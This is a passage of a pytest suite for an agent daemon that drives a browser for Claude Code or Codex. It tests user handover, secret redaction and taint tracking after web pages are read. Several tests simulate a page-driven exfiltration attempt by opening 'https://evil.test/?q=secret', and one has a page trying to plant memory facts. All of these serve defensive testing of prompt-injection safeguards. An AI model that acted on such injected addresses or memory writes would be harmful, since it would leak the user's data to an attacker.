        assert (await _hide_panel(bar, monkeypatch))[2] == [] and bar.d.hands.wheel["on"]
        await bar.end()


@pytest.mark.asyncio
async def test_the_word_today_of_a_turn_brings_no_page_over_the_persons(browserd, scope, monkeypatch):
    """`bombadil ask today` in the agent's shell, with an only calendar that hides its link."""
    day = "https://calendar.google.com/calendar/r/day"
    calendars = [{"connection": "calendar:c1", "name": "Work", "state": "blocked", "page": day}]
    async with Bar() as bar:
        async def events(*_a, **_k):
            return [], calendars
        monkeypatch.setattr(bar.d.agenda, "_events", events)
        await bar.ask("make me a token on example.com")
        await bar.tool("look")
        browserd.takes("signin")
        await bar.hears(lambda m: m == ROW)
        today = {"type": "prompt", "text": "today", "origin": "cli"}
        scope(TURNS)
        await _say(bar.tool_w, today)
        got = (await _events_until(bar.tool_r, lambda m: m.get("kind") == "error"))[-1]
        assert got["text"].startswith("The user has the browser at example.com, so that link was not opened")
        assert bar.d.panel.urls == [] and not bar.said(action="messages")         # and the person's line says nothing
        first = [connect_client.ConnectUnavailable("not yet")]                    # the service that is just starting

        async def later(*_a, **_k):
            if first:
                raise first.pop()
            return [], calendars
        monkeypatch.setattr(bar.d.agenda, "_events", later)
        await _say(bar.tool_w, today)
        await _events_until(bar.tool_r, lambda m: m.get("kind") == "error")
        assert bar.d.panel.urls == []
        calendars[0].update(page=None, state="ok", as_of=time.time())             # a day to draw is in nobody's way
        await _say(bar.tool_w, today)
        await bar.hears(lambda m: m.get("action") == "messages" and m.get("phase") == "done")
        calendars[0].update(page=day)
        scope(None)                                                               # the person's own word
        await _say(bar.tool_w, today)
        await until(lambda: bar.d.panel.urls == [day])


@pytest.mark.asyncio
@pytest.mark.parametrize("whose", [TURNS, JOBS])
async def test_a_link_of_the_machines_is_not_opened_over_the_persons_page(browserd, scope, monkeypatch, whose):
    async with Bar() as bar:
        opened = []
        monkeypatch.setattr(bar.d.launcher, "open_thing", lambda kind, value: opened.append(value) or (True, "Opened."))
        await bar.ask("make me a token on example.com")
        await bar.tool("look")
        browserd.takes("signin")
        await bar.hears(lambda m: m == ROW)
        url, r_w = "https://example.org/x", (bar.tool_r, bar.tool_w)

        async def says(msg):
            await _say(r_w[1], msg)
            return (await _events_until(r_w[0], lambda m: m.get("type") == "open-result"))[-1]
        scope(whose)
        for msg in ({"type": "open_url", "url": url}, {"type": "open", "kind": "url", "value": url}):
            got = await says(msg)
            assert got["ok"] is False
            assert got["text"].startswith("The user has the browser at example.com, so that link was not opened")
        assert bar.d.panel.urls == [] and opened == []
        # A folder in the drawer is not in their way.
        await _say(bar.tool_w, {"type": "open", "kind": "path", "value": str(paths.home())})
        await until(lambda: opened == [str(paths.home())])
        # Their own links open, and so do those of a coding session in a terminal in front of them.
        for i, mine in enumerate((None, CODING), 1):
            scope(mine)
            await _say(bar.tool_w, {"type": "open_url", "url": url})
            await until(lambda n=i: len(bar.d.panel.urls) == n)
            await _say(bar.tool_w, {"type": "open", "kind": "url", "value": url})
            await until(lambda n=i: len(opened) == 1 + n)
        scope(None)
        await bar.end()
        # The row is up and no turn runs: a job that one left behind is the machine's all the same.
        scope(whose)
        assert (await says({"type": "open_url", "url": url}))["ok"] is False
        scope(None)
        await _say(bar.w, {"type": "wheel", "op": "done"})
        await bar.hears(lambda m: m == NO_ROW)
        scope(whose)
        await _say(bar.tool_w, {"type": "open_url", "url": url})
        await until(lambda: len(bar.d.panel.urls) == 3)
        scope(None)


@pytest.mark.asyncio
async def test_a_link_the_turn_opens_takes_its_own_hand_off_the_page_first(browserd, scope):
    """The service sees a tab of nobody's come in front of the hand's, and would give the person the browser."""
    async with Bar() as bar:
        held = []
        bar.d.panel.open = lambda url, abandon=None: held.append((url, browserd.hand))
        await bar.ask("write the page and open it")
        await bar.tool("look")
        first = browserd.hand.name
        scope(TURNS)
        await _say(bar.tool_w, {"type": "open_url", "url": "https://example.org/x"})
        await until(lambda: held)
        assert held == [("https://example.org/x", None)] and browserd.ended == [first]
        ok, text = await bar.tool("click", ref="e1")                # its refs were the other page's
        assert not ok and text == browser_tools.LOOK_FIRST
        assert (await bar.tool("look"))[0] and browserd.hand.name != first
        scope(None)
        await bar.end()
        assert bar.said(type="wheel") == []


@pytest.mark.asyncio
async def test_a_link_the_turn_opens_does_not_cover_a_button_that_waits_for_them(browserd, scope):
    """It would take the row with it, and the turn ends by saying that the button is ready."""
    async with Bar() as bar:
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        await bar.tool("click", ref="e1")
        scope(TURNS)
        await _say(bar.tool_w, {"type": "open_url", "url": "https://example.org/x"})
        got = (await _events_until(bar.tool_r, lambda m: m.get("type") == "open-result"))[-1]
        assert got["ok"] is False and "Send" not in got["text"] and got["text"].startswith(
            "The browser waits for the user to press a button there at example.com, so that link was not opened over it.")
        scope(None)
        await bar.end()
        assert bar.d.panel.urls == [] and bar.said(type="wheel") == [{**ROW, "line": "Yours: Send"}]


@pytest.mark.asyncio
async def test_the_persons_own_link_does_not_take_the_hand_off_the_page(browserd, person):
    async with Bar() as bar:
        await bar.ask("look at this page")
        await bar.tool("look")
        await _say(bar.tool_w, {"type": "open_url", "url": "https://example.org/x"})
        await until(lambda: bar.d.panel.urls)
        assert browserd.hand is not None and browserd.ended == []
        await bar.end()


@pytest.mark.asyncio
async def test_whoever_ran_the_link_is_told_why_it_was_not_opened(browserd, scope):
    """The command itself, as a turn's shell or xdg-open runs it. Not a failure: those would try another browser."""
    command = Path(__file__).resolve().parents[1] / "bin" / "bombadil-browser"

    async def runs(bar):
        env = {**os.environ, "BOMBADIL_SOCKET": str(bar.d.socket_path)}
        return await asyncio.to_thread(subprocess.run, [sys.executable, str(command), "https://example.org/x"], env=env,
                                       capture_output=True, text=True, timeout=30)
    async with Bar() as bar:
        await bar.ask("make me a token on example.com")
        await bar.tool("look")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        scope(TURNS)
        got = await runs(bar)
        assert got.returncode == 0 and got.stdout == "" and bar.d.panel.urls == []
        assert got.stderr == ("bombadil-browser: The user has the browser at example.com, so that link was not opened "
                              "over it. Leave the browser alone, and give them the address in your closing line if "
                              "they need it.\n")
        scope(None)
        got = await runs(bar)
        assert (got.returncode, got.stderr) == (0, "")
        await until(lambda: bar.d.panel.urls == ["https://example.org/x"])
        await bar.end()


@pytest.mark.asyncio
async def test_a_button_they_pressed_during_the_turn_leaves_no_row_after_it(browserd, person):
    async with Bar() as bar:
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        await bar.tool("click", ref="e1")
        await bar.hears(lambda m: m.get("line") == "Yours: Send")
        browserd.presses()
        await bar.hears(lambda m: m == ROW)
        await bar.end()
        assert await bar.hears(lambda m: m.get("type") == "wheel") == NO_ROW
        await until(lambda: browserd.hand is None)
        assert "The user pressed “Send” themselves." in await bar.ask("thanks")
        await bar.end()


@pytest.mark.asyncio
async def test_a_button_that_waits_too_long_gives_the_browser_back_and_the_next_turn_hears_it(browserd, person,
                                                                                             monkeypatch):
    monkeypatch.setattr(browser_tools, "WHEEL_S", 0.4)
    async with Bar() as bar:
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        await bar.tool("click", ref="e1")
        await bar.end()
        assert bar.d.hands.wheel["on"]
        assert await bar.hears(lambda m: m == NO_ROW)
        await until(lambda: browserd.hand is None)
        assert "“Send” was not pressed." in await bar.ask("and now?")
        await bar.end()


@pytest.mark.asyncio
async def test_a_button_that_waits_is_on_the_row_after_the_turn_until_they_press_it(browserd, person):
    async with Bar() as bar:
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        ok, text = await bar.tool("click", ref="e1")
        assert not ok and text.startswith("“Send” reaches other people, so it is the user's to press.")
        row = await bar.hears(lambda m: m.get("type") == "wheel")
        assert row == {"type": "wheel", "on": True, "line": "Yours: Send", "host": "example.com"}
        await bar.end()
        assert "You have the browser" not in bar.lines() and bar.d.hands.wheel["on"]
        browserd.presses()
        assert await bar.hears(lambda m: m.get("type") == "wheel") == NO_ROW
        assert "The user pressed “Send” themselves." in await bar.ask("thanks")
        await bar.end()


@pytest.mark.asyncio
async def test_what_waits_in_the_browser_is_on_the_holding_card_and_a_click_on_it_shows_the_page(browserd, person):
    async with Bar() as bar:
        shown = []
        bar.d.panel.show = lambda: shown.append(1)
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        await bar.tool("click", ref="e1")
        await bar.end()
        await _say(bar.w, {"type": "holding"})
        card = (await bar.hears(lambda m: m.get("type") == "card"))["card"]
        row = card["rows"][0]
        assert (row["id"], row["title"], row["sub"], row["section"]) == \
            ("browser", "Yours: Send", "example.com", "Waiting for you")
        # A button's name is a page's words: the agent, which can ask what is held, hears that one waits and no more.
        said = holding.as_text(await bar.d._holding_rows())
        assert "The user has the browser, or a button in it waits for their press" in said and "Send" not in said
        await _say(bar.w, {"type": "card_action", "card": "holding", "row": "browser", "action": "open"})
        await until(lambda: shown == [1])
        browserd.presses()
        drawn = await bar.hears(lambda m: m.get("type") == "card" and m["card"]["id"] == "holding"
                                and all(r["id"] != "browser" for r in m["card"]["rows"]))
        assert drawn["refresh"] is True


@pytest.mark.asyncio
async def test_what_a_page_said_to_the_hands_is_not_the_persons_word_a_turn_later_either(browserd, person):
    async with Bar() as bar:
        bar.d.memory = Memory(links=False)
        remember = {"type": "memory-tool", "id": "m1", "op": "remember", "fact": "Likes oolong", "source": "you"}

        async def says(turn):
            await _say(bar.tool_w, {**remember, "turn": turn})
            return (await _events_until(bar.tool_r, lambda m: m.get("type") == "memory-result", 5))[-1]["text"]
        await bar.ask("open example.com")
        await bar.tool("open", url="https://example.com/")
        assert (await says(bar.turn)).startswith("Held for the user's Keep")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        await bar.end()
        await bar.ask("continue")
        assert (await says(bar.turn)).startswith("Held for the user's Keep")
        await bar.end()
        assert bar.d._page == "a page in the browser" and bar.d.memory.facts() == []


@pytest.mark.asyncio
async def test_a_button_that_was_not_pressed_is_said_to_the_next_turn(browserd, person):
    async with Bar() as bar:
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        await bar.tool("click", ref="e1")
        await bar.end()
        said = await bar.ask("change the greeting first")
        assert "your pointer was left on it at example.com" in said and "“Send” was not pressed." in said
        await bar.end()


@pytest.mark.asyncio
async def test_send_it_while_a_button_waits_says_whose_press_it_is_and_opens_no_mail(browserd, person, monkeypatch):
    from bombadil.launcher import SEND_LINE
    async with Bar() as bar:
        opened = []
        monkeypatch.setattr(bar.d.launcher, "open_mail", lambda **k: opened.append(k))
        await bar.ask("write to alex")
        await bar.tool("look")
        browserd.stop_at("hands_click", "leaving", "Send")
        await bar.tool("click", ref="e1")
        await bar.end()
        await _ask(bar.w, "send it")
        done = await bar.hears(lambda m: m.get("kind") == "local" and m.get("phase") == "done")
        assert done["ok"] and done["text"] == SEND_LINE and opened == []
        assert bar.d.turns == 1 and bar.d.hands.wheel["on"]         # no turn, and the button still waits
        browserd.presses()
        await bar.hears(lambda m: m == NO_ROW)
        assert (await bar.ask("send it")).endswith("send it")       # nothing waits: it is a prompt again
        await bar.end()


# -- stop --

@pytest.mark.asyncio
async def test_stop_in_the_middle_of_a_click_lets_go_at_once_and_says_what_it_was_doing(browserd):
    async with Bar() as bar:
        await bar.ask("make me a token")
        await bar.tool("look")
        browserd.delay("hands_click", "hang")
        click = asyncio.create_task(bar.tool("click", ref="e1"))
        await bar.hears(lambda m: m.get("text") == NAMED)
        await _say(bar.w, {"type": "stop"})
        assert await asyncio.wait_for(click, 1) == (False, browser_tools.OVER)
        await until(lambda: browserd.hand is None, 1)
        ended = await bar.hears(lambda m: m.get("kind") == "turn_end")
        assert ended["line"] == "Stopped while clicking “Generate token” on example.com."
        assert bar.said(type="wheel") == [] and browserd.watching == 0
        await until(lambda: bar.d.current is None)
    assert [e["line"] for e in _log() if e.get("kind") == "turn_end"] == ["Stopped while clicking on example.com."]
    assert _kept_anywhere("Generate token") == []


@pytest.mark.asyncio
async def test_stop_from_an_agents_process_stops_a_turn_and_leaves_the_row(browserd, scope):
    async with Bar() as bar:
        await bar.ask("look at this page")
        await bar.tool("look")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        scope(TURNS)
        assert (await bar.stop())["stopped"]                        # open to all, as it always was
        for msg in ({"type": "stop"}, {"type": "cancel"}, {"type": "local", "action": "stop"},
                    {"type": "prompt", "text": "stop"}):
            await _say(bar.w, msg)
        for _ in range(2):
            done = await bar.hears(lambda m: m.get("kind") == "local" and m.get("phase") == "done")
            assert done["text"] == "Nothing is running."
        await asyncio.sleep(0.2)
        assert bar.d.hands.wheel["on"] and browserd.hand is not None and bar.said(type="wheel") == [ROW]
        scope(None)


@pytest.mark.asyncio
async def test_stop_typed_with_only_the_row_up_does_not_say_that_something_is_stopping(browserd, person):
    async with Bar() as bar:
        await bar.ask("look at this page")
        await bar.tool("look")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        await bar.end()
        for words in ("Nothing is running. The browser is yours.", "Nothing is running."):
            await _ask(bar.w, "stop")
            done = await bar.hears(lambda m: m.get("kind") == "local" and m.get("phase") == "done")
            assert done["text"] == words and not bar.d.hands.wheel["on"]
        assert bar.said(type="wheel")[-1] == NO_ROW


@pytest.mark.asyncio
async def test_stop_leaves_them_the_browser_and_a_second_stop_with_no_turn_puts_the_row_away(browserd):
    async with Bar() as bar:
        await bar.ask("look at this page")
        await bar.tool("look")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        await bar.stop()
        assert bar.d.hands.wheel["on"] and browserd.hand is not None
        await _say(bar.w, {"type": "stop"})
        assert await bar.hears(lambda m: m.get("type") == "wheel") == NO_ROW
        await until(lambda: browserd.hand is None)


@pytest.mark.asyncio
async def test_undo_while_nothing_runs_does_not_take_the_row(browserd, monkeypatch):
    async with Bar() as bar:
        monkeypatch.setattr(bar.d.launcher, "run", lambda action: (True, "Undone."))
        await bar.ask("look at this page")
        await bar.tool("look")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        await bar.end()
        await _ask(bar.w, "undo")
        await bar.hears(lambda m: m.get("kind") == "local" and m.get("phase") == "done")
        assert bar.d.hands.wheel["on"]


# -- the machine's own panels --

@pytest.mark.asyncio
async def test_the_machines_own_app_in_front_of_the_browser_is_not_the_person_putting_it_away(browserd):
    async with Bar() as bar:
        await bar.ask("open notes, then look at this page")
        async with bar.in_front():
            pass
        assert not bar.d._browsed                                   # opening an app uses no page
        assert (await bar.tool("look"))[0]
        async with bar.in_front():                                  # while the window comes
            browserd.sets(holder="person", why="hidden")
            await until(lambda: browserd.hand is None)
            bar.d.hands._hid_until = 0.0
        assert (await bar.tool("look"))[0]
        browserd.sets(holder="person", why="hidden")                # ... and just after, or its os-mcp died in it
        await until(lambda: browserd.hand is None)
        assert bar.said(type="wheel") == [] and (await bar.tool("look"))[0]
        bar.d.hands._hid_until = 0.0                                # a while later
        browserd.sets(holder="person", why="hidden")
        assert await bar.hears(lambda m: m.get("type") == "wheel") == ROW
        await bar.end()


@pytest.mark.asyncio
async def test_os_mcps_own_show_panel_tells_agentd_whose_doing_it_is(browserd, monkeypatch):
    async with Bar() as bar:
        await bar.ask("look at this page, then show the terminal")
        assert (await bar.tool("look"))[0]
        monkeypatch.setenv("BOMBADIL_TURN", str(bar.turn))
        shown = []

        class Hyprland:
            def panel(self, name, show=True):
                shown.append((name, set(bar.d.hands._hiding)))
                browserd.sets(holder="person", why="hidden")      # what the service makes of it
                return f"panel {name} shown"
        os_mcp = mcp_server.OsTools(Hyprland(), agentd._NoSnapshots())
        for name in ("terminal", "browser"):
            call = {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                    "params": {"name": "show_panel", "arguments": {"name": name}}}
            answer = await asyncio.to_thread(os_mcp.handle, call)
            assert answer["result"]["content"][0]["text"] == f"panel {name} shown"
            await until(lambda: not bar.d.hands._hiding)
            if name == "terminal":
                assert (await bar.tool("look"))[0] and bar.said(type="wheel") == []
                bar.d.hands._hid_until = 0.0
        assert [(name, len(under_way)) for name, under_way in shown] == [("terminal", 1), ("browser", 0)]
        assert await bar.hears(lambda m: m.get("type") == "wheel") == ROW     # its own panel is not in its way
        await bar.end()


@pytest.mark.asyncio
async def test_a_browser_put_away_before_an_announced_panel_comes_is_the_persons_doing(browserd):
    """Claude Code prints all calls of a message before it makes the first. With a long command in front of show_panel
    the browser that goes meanwhile was put away by the person."""
    async with Bar() as bar:
        await bar.ask("look at this page, then build it and show the terminal")
        assert (await bar.tool("look"))[0]
        for step in ({"name": "Bash", "input": {"command": "make"}, "id": "b1"},
                     {"name": "mcp__bombadil-os__show_panel", "input": {"name": "terminal"}, "id": "p1"}):
            await bar.d._on_event({"kind": "tool", **step}, None, {}, None, False)
        browserd.sets(holder="person", why="hidden")
        assert await bar.hears(lambda m: m.get("type") == "wheel") == ROW
        assert (await bar.tool("look"))[0] is False
        await bar.end()


# -- where the hands may go --

@pytest.mark.asyncio
async def test_a_turn_that_read_a_web_page_may_go_to_what_was_typed_and_not_to_what_the_page_says(browserd):
    async with Bar() as bar:
        await bar.ask("read the news and open example.com")
        assert (await bar.tool("open", url="https://anywhere.test/x"))[0]
        read = {"kind": "tool", "name": "WebFetch", "input": {"url": "https://news.test/"}, "id": "f1"}
        await bar.d._on_event(read, None, {}, None, False)
        assert await bar.tool("open", url="https://evil.test/?q=secret") == (False, browser_tools.RULE_5)
        assert (await bar.tool("open", url="https://example.com/x"))[0]
        await bar.end()


@pytest.mark.asyncio
async def test_an_opens_own_step_read_before_the_call_does_not_hold_it(browserd, person):
    """Claude Code and Codex both print a tool call before they make it, so agentd can read the step before the call
    arrives. Nothing of the page has been read then."""
    async with Bar() as bar:
        await bar.ask("open my settings page")                      # no address among the person's words
        url = "https://example.com/settings"
        step = {"kind": "tool", "name": "mcp__bombadil-os__browser_open", "input": {"url": url}, "id": "o1"}
        await bar.d._on_event(step, None, {}, None, False)
        ok, text = await bar.tool("open", url=url)
        assert ok, text
        # What that page said has been read now: the next one takes the person's words, a link or a search.
        assert await bar.tool("open", url="https://evil.test/?q=secret") == (False, browser_tools.RULE_5)
        assert bar.d._tainted(bar.turn)
        await bar.end()


def _step(tool, **given):
    name = f"mcp__bombadil-os__{tool}" if tool.islower() else tool
    return {"kind": "tool", "name": name, "input": given, "id": f"id-{tool}"}


@pytest.mark.asyncio
@pytest.mark.parametrize("beside", [_step("browser_look"), _step("browser_scroll", to="down"), _step("screenshot"),
                                    _step("WebSearch", query="opening hours")], ids=lambda s: s["id"])
async def test_what_is_announced_beside_an_open_does_not_hold_it(browserd, person, beside):
    """All calls of one message are printed before the first is made: the address was chosen before any was answered.
    It is known letter for letter, and an address asked for after something was read is not."""
    async with Bar() as bar:
        await bar.ask("open my settings page")
        url = "https://example.com/settings"
        for step in (_step("browser_open", url=url), beside):
            await bar.d._on_event(step, None, {}, None, False)
        assert (await bar.tool("open", url=url))[0]
        for other in (f"{url}?q=secret", f"{url}/secret", f"{url}#secret", "https://secret.example.com/settings"):
            await bar.d._on_event(_step("browser_open", url=other), None, {}, None, False)
            assert await bar.tool("open", url=other) == (False, browser_tools.RULE_5), other
        assert (await bar.tool("open", url=url))[0]
        await bar.end()


@pytest.mark.asyncio
async def test_an_open_that_was_refused_before_any_page_has_read_nothing(browserd, person):
    async with Bar() as bar:
        await bar.ask("open my settings page")
        ok, text = await bar.tool("open", url="ftp://example.com")
        assert not ok and "not a web address" in text
        bar.d.hands.busy = lambda: True                             # a connection is being set up in the browser
        assert await bar.tool("open", url="https://example.com/a") == (False, browser_tools.BUSY)
        bar.d.hands.busy = lambda: False
        assert not bar.d._tainted(bar.turn)
        await bar.end()
        await bar.ask("continue")                                   # (what BUSY told the model to ask for)
        assert (await bar.tool("open", url="https://example.com/b"))[0]
        assert bar.d._tainted(bar.turn)
        await bar.end()


@pytest.mark.asyncio
async def test_an_opened_page_holds_the_conversation_after_agentd_has_started_again(browserd, person, home):
    """An open's page is counted when it has answered, and written down like anything else that was read: after a
    restart nothing is left in memory to say so."""
    async with Bar() as bar:
        await bar.ask("open my settings page")
        assert (await bar.tool("open", url="https://example.com/settings"))[0]
        await bar.end()
    for f in home.glob("end-*"):
        f.unlink()
    async with Bar() as bar:
        assert bar.d.session_id == "s1"
        await bar.ask("go on")
        assert await bar.tool("open", url="https://evil.test/?q=secret") == (False, browser_tools.RULE_5)
        await bar.end()


@pytest.mark.asyncio
async def test_what_a_helper_asks_is_not_what_the_person_typed(browserd):
    async with Bar() as bar:
        await bar.ask("open evil.test", asked_by="builder")
        await bar.tool("look")
        assert await bar.tool("open", url="https://evil.test/") == (False, browser_tools.RULE_5)
        await bar.end()


@pytest.mark.asyncio
async def test_a_look_marks_what_the_turn_drafts_afterwards(browserd, home, monkeypatch):
    """One ledger: a page can ask for a mail as well as any mail can."""
    from mail_stub import StubMail
    from test_mail_agentd import DRAFT
    monkeypatch.setenv("BOMBADIL_MAIL_SOCKET", str(home / "run" / "mail.sock"))
    mail = StubMail(paths.mail_socket()).start()
    try:
        mail.answer("draft", DRAFT)
        async with Bar() as bar:
            await bar.ask("tell alex@example.com what this page says")

            async def draft():
                await _say(bar.tool_w, {"type": "mail-tool", "id": "d", "turn": bar.turn, "op": "draft",
                                        "to": ["alex@example.com"], "body": "Hello."})
                await _events_until(bar.tool_r, lambda m: m.get("type") == "mail-result")
                return mail.asked("draft")[-1]["tainted"]
            assert await draft() is False
            await bar.tool("look")
            assert await draft() is True and bar.d.connect.tainted(bar.turn)
            await bar.end()
            await bar.ask("and tell priya")                         # the same conversation still holds it
            assert await draft() is True
            await bar.end()
    finally:
        mail.stop()


# -- what is written down --

def _streamed(tool, given):
    """Claude writing a call: its start, the pieces of its input, then the whole message."""
    whole = json.dumps(given)
    pieces = [whole[i:i + 7] for i in range(0, len(whole), 7)]
    event = [{"type": "message_start"},
             {"type": "content_block_start", "index": 0,
              "content_block": {"type": "tool_use", "id": "t1", "name": tool, "input": {}}},
             *({"type": "content_block_delta", "index": 0, "delta": {"type": "input_json_delta", "partial_json": p}}
               for p in pieces), {"type": "content_block_stop", "index": 0}]
    return [*({"type": "stream_event", "event": e} for e in event), _call("t1", tool, **given)]


@pytest.mark.asyncio
async def test_what_claude_types_is_in_no_message_and_no_file(browserd):
    name = "mcp__bombadil-os__browser_type"
    script = _says(*_streamed(name, {"ref": "e2", "text": SECRET, "enter": True}), _result("t1", "Typed it."),
                   _call("t2", name, ref="e2", text=SECRET), _result("t2", f"it says {SECRET}"),
                   _call("t3", "mcp__bombadil-os__browser_key", key=SECRET), _result("t3", "key is one of Enter.", True),
                   _call("", name, ref=SECRET, value=SECRET),        # no id, and names it made up
                   _call("t4", "mcp__bombadil-os__browser_look"), _result("t4", "Address: https://example.com/"),
                   _call("t5", "mcp__bombadil-os__browser_click", ref="e1"),
                   _result("t5", "“Pay Alex 12” reaches other people, so it is the user's to press.", True))
    async with Bar(Scripted(script)) as bar:
        await _ask(bar.w, "fill it in")
        await bar.hears(lambda m: m.get("kind") == "turn_end")
        await until(lambda: bar.d.current is None)
        assert SECRET not in json.dumps(bar.heard) and "Pay Alex" not in json.dumps(bar.heard)
        calls = {m["id"]: m["input"] for m in bar.said(kind="tool")}
        assert calls["t1"] == {"ref": "e2", "text": "[typed text not kept]", "enter": True}
        assert calls["t3"] == {"key": "[typed text not kept]"} and calls["t5"] == {"ref": "e1"}
        assert {m["id"]: m["output"] for m in bar.said(kind="tool_result")} == {
            "t1": "[page not kept]", "t2": "[page not kept]", "t3": "key is one of Enter.", "t4": "[page not kept]",
            "t5": "[left for you]"}
        assert "Typing on the page" in bar.lines()
    assert _kept_anywhere(SECRET) == [] and _kept_anywhere("Pay Alex") == []


@pytest.mark.asyncio
async def test_what_codex_types_is_in_no_message_and_no_file(browserd):
    def item(state, **more):
        return {"type": f"item.{state}", "item": {"id": "m1", "type": "mcp_tool_call", "server": "bombadil-os",
                                                  "tool": "browser_type",
                                                  "arguments": {"ref": "e2", "text": SECRET}, **more}}
    done = {"content": [{"type": "text", "text": f"Typed it: {SECRET}"}]}
    script = ("import json, sys\nsys.stdin.read()\n"
              f"for m in {[item('started'), item('completed', status='completed', result=done)]!r}:\n"
              "    print(json.dumps(m), flush=True)\n"
              "print(json.dumps({'type': 'turn.completed'}), flush=True)\n")
    async with Bar(ScriptedCodex(script)) as bar:
        await _ask(bar.w, "fill it in")
        await bar.hears(lambda m: m.get("kind") == "turn_end")
        await until(lambda: bar.d.current is None)
        assert [m["input"] for m in bar.said(kind="tool")] == [{"ref": "e2", "text": "[typed text not kept]"}]
        assert [m["output"] for m in bar.said(kind="tool_result")] == ["[page not kept]"]
        assert SECRET not in json.dumps(bar.heard)
    assert _kept_anywhere(SECRET) == []


def test_a_line_of_the_cli_about_the_browser_that_cannot_be_read_is_not_repeated(capsys):
    class Source:
        name = "claude"

    def broken():
        raise KeyError("content")
        yield
    raw = json.dumps(_call("t1", "mcp__bombadil-os__browser_type", text=SECRET))
    assert list(agentd._safely(broken(), Source(), raw)) == []
    assert SECRET not in (err := capsys.readouterr().err) and "could not read" in err
    assert list(agentd._safely(broken(), Source(), '{"type": "other"}')) == []
    assert "other" in capsys.readouterr().err


@pytest.mark.asyncio
async def test_no_line_of_a_turn_that_used_the_browser_is_repeated_when_it_cannot_be_read(browserd, capsys):
    """The answer of a browser tool does not name it, and the exception can quote what it could not read."""
    class Trips(Scripted):
        def parse(self, line):
            if "trip" in line:
                raise ValueError(f"what is {line}")
            yield from super().parse(line)

    def script(tool):
        return _says(_call("t1", tool), _result("t1", f"trip {SECRET}"))
    async with Bar(Trips(script("mcp__bombadil-os__browser_read"))) as bar:
        for tool, repeated in (("mcp__bombadil-os__browser_read", False), ("Bash", True)):
            bar.d.provider.script = script(tool)
            await _ask(bar.w, "go on")
            await bar.hears(lambda m: m.get("kind") == "turn_end")
            await until(lambda: bar.d.current is None)
            err = capsys.readouterr().err
            assert "skipped a claude line it could not read (ValueError" in err and (SECRET in err) is repeated


@pytest.mark.asyncio
async def test_what_is_left_for_the_person_is_no_failure_in_details_or_for_the_loop(browserd):
    os_mcp = "mcp__bombadil-os__"
    theirs = f"The user has the browser at bank.test. {browser_tools.LEAVE_IT}Say continue."

    def hides(tool_id, panel):
        return {"type": "assistant", "message": {"content": [
            {"type": "tool_use", "id": tool_id, "name": os_mcp + "hide_panel", "input": {"name": panel}}]}}
    script = _says(
        _call("t1", os_mcp + "browser_click", ref="e1"),
        _result("t1", "“Pay Alex 12” reaches other people, so it is the user's to press. The pointer is on it.", True),
        _call("t2", os_mcp + "browser_look"), _result("t2", theirs, True),
        hides("t3", "browser"), _result("t3", theirs, True),
        _call("t4", os_mcp + "browser_key", key="F13"), _result("t4", "key is one of Enter.", True),
        hides("t5", "files"), _result("t5", "panel files hidden"),
        hides("t6", "nope"), _result("t6", "ValueError: no such panel", True))
    async with Bar(Scripted(script)) as bar:
        await _ask(bar.w, "pay alex")
        await bar.hears(lambda m: m.get("kind") == "turn_end")
        await until(lambda: bar.d.current is None)
        left = ("[left for you]", False)
        assert {m["id"]: (m["output"], m["error"]) for m in bar.said(kind="tool_result")} == {
            "t1": left, "t2": left, "t3": left, "t4": ("key is one of Enter.", True),
            "t5": ("panel files hidden", False), "t6": ("ValueError: no such panel", True)}
    shown = list(watch.Renderer().lines(_log()))
    assert shown.count("  │ left for you") == 3 and sum("failed" in line for line in shown) == 2
    assert _kept_anywhere("Pay Alex") == [] and _kept_anywhere("bank.test") == []


@pytest.mark.asyncio
async def test_what_an_address_carries_is_in_no_message_and_no_file(browserd):
    name = "mcp__bombadil-os__browser_open"
    address = "https://alex:hunter2@example.com:8443/reset?token=s3cr3t-t0ken&next=/home#also-s3cr3t"
    script = _says(*_streamed(name, {"url": address}), _result("t1", f"Opened it. Address: {address}"),
                   _call("t2", name, url="example.com/in#s3cr3t-t0ken"), _result("t2", "Opened it."))
    async with Bar(Scripted(script)) as bar:
        await _ask(bar.w, "open the link")
        await bar.hears(lambda m: m.get("kind") == "turn_end")
        await until(lambda: bar.d.current is None)
        calls = {m["id"]: m["input"] for m in bar.said(kind="tool")}
        assert calls["t1"] == {"url": "https://example.com:8443/reset"} and calls["t2"] == {"url": "example.com/in"}
        said = json.dumps(bar.heard)
    for secret in ("s3cr3t", "hunter2"):
        assert secret not in said and _kept_anywhere(secret) == []


# -- a turn that runs twice --

@pytest.mark.asyncio
async def test_a_turn_that_runs_again_is_told_again_and_a_helpers_is_still_a_helpers(browserd, person, monkeypatch):
    """The CLI found its login gone, so the same ask runs once more. It was the first try that took the browser back."""
    class Gone(Scripted):
        def signed_out(self, text):
            return "logged out" in str(text)

        def command(self, turn, workdir):
            told.append(turn.prompt)
            return super().command(turn, workdir) if not once or once.pop() else [
                "sh", "-c", "cat > /dev/null; echo 'logged out' >&2; exit 1"]
    told, once = [], []
    async with Bar(Gone(WAITS)) as bar:
        async def signed_in_again():
            await bar.d._set_access("ready")
            bar.d._wake.set()
        monkeypatch.setattr(bar.d, "start_signin", signed_in_again)
        await bar.ask("look at this page")
        await bar.tool("look")
        browserd.takes()
        await bar.hears(lambda m: m == ROW)
        await bar.end()
        once.append(False)
        assert "the user had it at example.com" in await bar.ask("continue")
        assert len(told) == 3 and told[1] == told[2]
        await bar.end()
        once.append(False)
        await bar.ask("run the tests", asked_by="builder")
        assert [m["asked_by"] for m in bar.said(kind="turn_start")][-2:] == ["builder", "builder"]
        assert bar.d.turn_prompt is None
        await bar.end()


# -- with a real browser --

